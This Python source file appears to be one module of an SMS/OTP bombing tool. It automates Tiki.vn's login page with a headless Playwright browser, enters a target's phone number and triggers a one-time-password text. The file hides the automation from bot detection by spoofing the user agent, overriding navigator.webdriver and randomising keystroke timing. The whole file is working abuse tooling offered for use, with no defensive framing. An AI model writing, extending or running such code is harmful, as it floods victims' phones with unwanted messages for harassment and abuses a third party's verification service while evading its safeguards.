"""
Tiki VN OTP spammer — Browser automation with Playwright.
Uses Tiki registration flow to trigger OTP.
"""
import time
import random
from loguru import logger
from src.base import BaseSpammer

try:
    from playwright.sync_api import sync_playwright
    HAS_PLAYWRIGHT = True
except ImportError:
    HAS_PLAYWRIGHT = False


class TikiSpammer(BaseSpammer):
    name = "Tiki"
    country = "VN"

    _LOGIN_URL = "https://tiki.vn/customer/login"

    @staticmethod
    def _format_phone(phone: str) -> str:
        if phone.startswith("+84"):
            return "0" + phone[3:]
        if phone.startswith("84") and len(phone) > 9:
            return "0" + phone[2:]
        return phone

    def send(self, phone: str) -> bool:
        if not HAS_PLAYWRIGHT:
            logger.debug(f"[{self.name}] Playwright not installed")
            return False

        formatted = self._format_phone(phone)
        try:
            with sync_playwright() as p:
                browser = p.chromium.launch(
                    headless=True,
                    args=[
                        "--no-sandbox",
                        "--disable-blink-features=AutomationControlled",
                        "--disable-dev-shm-usage",
                    ],
                )
                context = browser.new_context(
                    user_agent="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.0.0 Safari/537.36",
                    locale="vi-VN",
                    viewport={"width": 1280, "height": 720},
                )
                context.add_init_script("""
                    Object.defineProperty(navigator, 'webdriver', {get: () => undefined});
                """)

                page = context.new_page()

                # Track OTP API calls
                otp_sent = False
                def on_response(response):
                    nonlocal otp_sent
                    url = response.url
                    if any(kw in url.lower() for kw in ["otp", "send-verification", "login", "sms"]):
                        if response.status == 200:
                            otp_sent = True

                page.on("response", on_response)
                page.goto(self._LOGIN_URL, wait_until="domcontentloaded", timeout=20000)
                time.sleep(3)

                # Fill phone number
                phone_input = page.locator("input[type='tel'], input[name='phone'], input[placeholder*='Số điện thoại'], input[placeholder*='phone'], input[type='text']").first
                phone_input.click()
                for ch in formatted:
                    phone_input.press(ch)
                    time.sleep(random.uniform(0.04, 0.10))
                time.sleep(1)

                # Click continue button
                btn_selectors = [
                    "button:has-text('Tiếp tục')",
                    "button:has-text('Continue')",
                    "button:has-text('Đăng nhập')",
                    "button:has-text('Gửi mã')",
                    "button[type='submit']",
                ]
                clicked = False
                for sel in btn_selectors:
                    btn = page.locator(sel).first
                    if btn.count() > 0 and btn.is_visible():
                        try:
                            btn.click(timeout=3000)
                            clicked = True
                            break
                        except Exception:
                            continue

                if not clicked:
                    browser.close()
                    return False

                # Wait for OTP API response
                time.sleep(5)
                browser.close()
                return otp_sent

        except Exception as e:
            logger.debug(f"[{self.name}] Browser error: {e}")
            return False
